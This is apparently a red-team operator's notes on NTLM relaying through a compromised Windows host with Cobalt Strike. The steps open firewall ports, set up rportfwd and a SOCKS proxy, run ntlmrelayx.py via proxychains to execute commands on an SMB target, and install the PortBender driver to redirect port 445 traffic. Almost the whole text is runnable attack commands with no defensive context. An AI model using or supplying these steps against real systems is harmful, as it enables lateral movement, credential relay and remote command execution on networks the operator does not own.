1. obtain a beacon as SYSTEM
2. allow ports 8445 and 8080 inbound on the firewall

```
powershell New-NetFirewallRule -DisplayName "8445" -Direction Inbound -Protocol TCP -Action Allow -LocalPort 8445
powershell New-NetFirewallRule -DisplayName "8080" -Direction Inbound -Protocol TCP -Action Allow -LocalPort 8080
```

3. configure rportfwd

```
rportfwd 8080 localhost 80
rportfwd 8445 localhost 445
```

4. setup socks proxy 

```
socks 1080
```

5. Configure proxychains to use the socks proxy 
6. run ntlmrelay

```
proxychains ntlmrelayx.py -t smb://<target> -smb2support --no-http-server --no-wcf-server -c <command>
```
If hosting a payload on team server `blah:80\payload`, the IP of the hosting server needs to be the IP of the host being proxied through. And it would be on port 8080 to redirect to port 80. 

7. Upload PortBender https://github.com/praetorian-inc/PortBender to the C:\Windows\system32\drivers folder and load PortBender.cna within Cobalt Strike > Script Manager 
8. Use portbender to redirect traffic from TCP/445 to TCP/8445

`PortBender redirect 445 8445`

